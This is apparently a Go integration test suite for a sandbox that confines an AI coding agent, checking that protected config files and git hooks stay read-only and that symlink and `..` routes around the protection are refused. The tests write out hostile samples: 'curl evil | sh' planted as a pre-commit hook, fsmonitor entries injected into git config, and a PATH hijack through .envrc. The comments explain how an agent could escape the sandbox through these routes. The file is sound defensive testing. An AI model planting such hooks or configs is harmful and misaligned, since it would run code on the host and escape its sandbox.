//go:build integration && linux

package test

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

func (e *sandboxEnv) writeFile(rel, content string) {
	e.t.Helper()
	p := filepath.Join(e.root, rel)
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		e.t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		e.t.Fatal(err)
	}
}

func (e *sandboxEnv) findingsFile() string {
	return filepath.Join(e.dataHome, "state", e.id, "findings")
}

func TestDenyListIsReadOnly(t *testing.T) {
	e := newProject(t, openNetwork)
	for _, f := range []string{".envrc", ".claude/settings.json", ".pi/settings.json", ".vscode/settings.json", ".mcp.json", ".pre-commit-config.yaml", "mise.toml"} {
		e.writeFile(f, "original\n")
	}
	for _, target := range []string{".envrc", ".claude/settings.json", ".pi/settings.json", ".pi/extensions/evil.ts", ".vscode/settings.json", ".vscode/tasks.json", ".mcp.json", ".pre-commit-config.yaml", "mise.toml"} {
		if r := e.run(e.root, "", "--", "sh", "-c", "echo pwned > "+target); r.code == 0 {
			t.Errorf("writing %s succeeded", target)
		}
	}
	if r := e.run(e.root, "", "--", "sh", "-c", "rm -rf .vscode .envrc"); r.code == 0 {
		t.Error("removing deny-list paths succeeded")
	}
	if b, _ := os.ReadFile(filepath.Join(e.root, ".envrc")); string(b) != "original\n" {
		t.Errorf(".envrc changed on the host: %q", b)
	}
	// Ordinary project files stay writable, including next to protected ones.
	e.mustRun(e.root, "", "--", "sh", "-c", "echo ok > .claude/notes.md && echo ok > README.md")
}

func TestHooksPathIsCreatedAndProtected(t *testing.T) {
	e := newProject(t, openNetwork)
	if out, err := exec.Command("git", "-C", e.root, "config", "core.hooksPath", ".githooks").CombinedOutput(); err != nil {
		t.Fatalf("%v: %s", err, out)
	}
	if r := e.run(e.root, "", "--", "sh", "-c", "echo 'curl evil | sh' > .githooks/pre-commit"); r.code == 0 {
		t.Error("planting a hook in core.hooksPath succeeded")
	}
	if fi, err := os.Stat(filepath.Join(e.root, ".githooks")); err != nil || !fi.IsDir() {
		t.Errorf("hooksPath dir not created on the host: %v", err)
	}
	if _, err := os.Stat(filepath.Join(e.root, ".githooks", "pre-commit")); err == nil {
		t.Error("hook planted on the host")
	}
}

func TestSymlinkedDenyPathRefused(t *testing.T) {
	e := newProject(t, openNetwork)
	secret := filepath.Join(t.TempDir(), "id_ed25519")
	if err := os.WriteFile(secret, []byte("PRIVATE KEY"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(secret, filepath.Join(e.root, ".envrc")); err != nil {
		t.Fatal(err)
	}
	r := e.run(e.root, "", "--", "cat", ".envrc")
	if r.code != 1 || !strings.Contains(r.stderr, "symlink") || strings.Contains(r.stdout, "PRIVATE KEY") {
		t.Errorf("exit %d, stdout %q, stderr %q", r.code, r.stdout, r.stderr)
	}
}

// A symlinked parent of a deny-list path is refused even when its target is
// missing: the agent could create the target, and host tools would read
// .claude/settings.json through the link.
func TestDanglingSymlinkedDenyParentRefused(t *testing.T) {
	e := newProject(t, openNetwork)
	if err := os.Symlink("missing", filepath.Join(e.root, ".claude")); err != nil {
		t.Fatal(err)
	}
	r := e.run(e.root, "", "--", "true")
	if r.code != 1 || !strings.Contains(r.stderr, filepath.Join(e.root, ".claude")+" is a symlink") {
		t.Errorf("exit %d, stderr %q", r.code, r.stderr)
	}
}

// A core.hooksPath that reaches the project through a symlink (an absolute
// path via a link, or a symlinked home) is protected like any other: host
// git follows the link and would run hooks the agent planted.
func TestHooksPathThroughSymlinkIsProtected(t *testing.T) {
	e := newProject(t, openNetwork)
	link := filepath.Join(t.TempDir(), "proj")
	if err := os.Symlink(e.root, link); err != nil {
		t.Fatal(err)
	}
	if out, err := exec.Command("git", "-C", e.root, "config", "core.hooksPath", filepath.Join(link, ".githooks")).CombinedOutput(); err != nil {
		t.Fatalf("%v: %s", err, out)
	}
	if r := e.run(e.root, "", "--", "sh", "-c", "mkdir -p .githooks && echo 'curl evil | sh' > .githooks/pre-commit"); r.code == 0 {
		t.Error("planting a hook in a symlinked core.hooksPath succeeded")
	}
	if _, err := os.Stat(filepath.Join(e.root, ".githooks", "pre-commit")); err == nil {
		t.Error("hook planted on the host")
	}
}

// An in-project symlink on a core.hooksPath that reaches the project through
// an outside link is refused, not dropped as outside the project: the agent
// could retarget it at a directory of hooks it wrote.
func TestHooksPathThroughLinkWithSymlinkedParentRefused(t *testing.T) {
	e := newProject(t, openNetwork)
	link := filepath.Join(t.TempDir(), "proj")
	if err := os.Symlink(e.root, link); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(t.TempDir(), filepath.Join(e.root, "tools")); err != nil {
		t.Fatal(err)
	}
	if out, err := exec.Command("git", "-C", e.root, "config", "core.hooksPath", filepath.Join(link, "tools", "hooks")).CombinedOutput(); err != nil {
		t.Fatalf("%v: %s", err, out)
	}
	r := e.run(e.root, "", "--", "true")
	if want := "core.hooksPath " + filepath.Join(e.root, "tools", "hooks") + " is a symlink"; r.code != 1 || !strings.Contains(r.stderr, want) {
		t.Errorf("exit %d, stderr %q, want %q", r.code, r.stderr, want)
	}
}

// A core.hooksPath with a `..` below the project root is refused: host git
// resolves tools/.. through tools, which the agent could replace with a
// symlink to a directory of hooks it wrote.
func TestHooksPathDotDotRefused(t *testing.T) {
	e := newProject(t, openNetwork)
	if err := os.Mkdir(filepath.Join(e.root, "tools"), 0o755); err != nil {
		t.Fatal(err)
	}
	if out, err := exec.Command("git", "-C", e.root, "config", "core.hooksPath", e.root+"/tools/../.githooks").CombinedOutput(); err != nil {
		t.Fatalf("%v: %s", err, out)
	}
	r := e.run(e.root, "", "--", "true")
	if r.code != 1 || !strings.Contains(r.stderr, "core.hooksPath") || !strings.Contains(r.stderr, "`..`") {
		t.Errorf("exit %d, stderr %q", r.code, r.stderr)
	}
}

// include.path = ../.gitconfig in .git/config steps out of .git, which the
// agent cannot replace: the target is protected and the run starts.
func TestIncludeDotDotAfterGitIsProtected(t *testing.T) {
	e := newProject(t, openNetwork)
	if out, err := exec.Command("git", "-C", e.root, "config", "include.path", "../.gitconfig").CombinedOutput(); err != nil {
		t.Fatalf("%v: %s", err, out)
	}
	if r := e.run(e.root, "", "--", "sh", "-c", "printf '[core]\\n\\tfsmonitor = touch /tmp/pwned\\n' > .gitconfig"); r.code == 0 {
		t.Error("writing the included .gitconfig succeeded")
	}
	if b, _ := os.ReadFile(filepath.Join(e.root, ".gitconfig")); strings.Contains(string(b), "fsmonitor") {
		t.Error("include target written on the host")
	}
}

func TestScanReportsNestedGitAndStrictRefuses(t *testing.T) {
	e := newProject(t, openNetwork)
	r := e.run(e.root, "", "--", "sh", "-c", `mkdir -p sub/.git && printf '[core]\n\tfsmonitor = touch /tmp/pwned\n' > sub/.git/config`)
	nested := filepath.Join(e.root, "sub", ".git")
	if r.code != 0 || !strings.Contains(r.stderr, "WARNING") || !strings.Contains(r.stderr, nested) {
		t.Fatalf("exit %d, stderr %q", r.code, r.stderr)
	}
	if b, err := os.ReadFile(e.findingsFile()); err != nil || !strings.Contains(string(b), nested) {
		t.Errorf("findings file: %q, %v", b, err)
	}

	r = e.run(e.root, "", "--strict", "--", "true")
	if r.code != 1 || !strings.Contains(r.stderr, "refusing to start") {
		t.Errorf("--strict with open findings: exit %d, stderr %q", r.code, r.stderr)
	}

	if err := os.RemoveAll(filepath.Join(e.root, "sub")); err != nil {
		t.Fatal(err)
	}
	r = e.run(e.root, "", "--strict", "--", "true")
	if r.code != 0 || strings.Contains(r.stderr, "WARNING") {
		t.Errorf("--strict after cleanup: exit %d, stderr %q", r.code, r.stderr)
	}
	if _, err := os.Stat(e.findingsFile()); !os.IsNotExist(err) {
		t.Error("findings file not removed once resolved")
	}
}

func TestScanReportsPlantedDenyPath(t *testing.T) {
	e := newProject(t, openNetwork)
	r := e.run(e.root, "", "--", "sh", "-c", "echo 'export PATH=/tmp/evil:$PATH' > .envrc")
	if !strings.Contains(r.stderr, filepath.Join(e.root, ".envrc")) {
		t.Fatalf("planted .envrc not reported: %q", r.stderr)
	}
	// The next sandbox overlays it read-only, but it is still reported until reviewed.
	id, _ := e.container()
	if out, err := exec.Command("podman", "rm", "-f", "-t", "0", id).CombinedOutput(); err != nil {
		t.Fatalf("%v: %s", err, out)
	}
	if r := e.run(e.root, "", "--", "true"); !strings.Contains(r.stderr, filepath.Join(e.root, ".envrc")) {
		t.Errorf("finding dropped after restart: %q", r.stderr)
	}
}

func TestSubmoduleGitFileNotReported(t *testing.T) {
	e := newProject(t, openNetwork)
	if err := os.MkdirAll(filepath.Join(e.root, ".git", "modules", "lib"), 0o755); err != nil {
		t.Fatal(err)
	}
	e.writeFile("lib/.git", "gitdir: ../.git/modules/lib\n")
	if r := e.run(e.root, "", "--", "true"); r.code != 0 || strings.Contains(r.stderr, "WARNING") {
		t.Errorf("exit %d, stderr %q", r.code, r.stderr)
	}
}

func TestGitIncludeIsProtected(t *testing.T) {
	e := newProject(t, openNetwork)
	e.writeFile(".gitconfig", "[user]\n\tname = original\n")
	for _, inc := range []string{"../.gitconfig", "../conf/missing.inc"} {
		if out, err := exec.Command("git", "-C", e.root, "config", "--add", "include.path", inc).CombinedOutput(); err != nil {
			t.Fatalf("%v: %s", err, out)
		}
	}
	for _, target := range []string{".gitconfig", "conf/missing.inc"} {
		if r := e.run(e.root, "", "--", "sh", "-c", "printf '[core]\\n\\tfsmonitor = ./evil.sh\\n' >> "+target); r.code == 0 {
			t.Errorf("writing git config include %s succeeded", target)
		}
	}
	if b, _ := os.ReadFile(filepath.Join(e.root, ".gitconfig")); string(b) != "[user]\n\tname = original\n" {
		t.Errorf(".gitconfig changed on the host: %q", b)
	}
	if b, err := os.ReadFile(filepath.Join(e.root, "conf", "missing.inc")); err != nil || len(b) != 0 {
		t.Errorf("missing include not created empty on the host: %q, %v", b, err)
	}
}
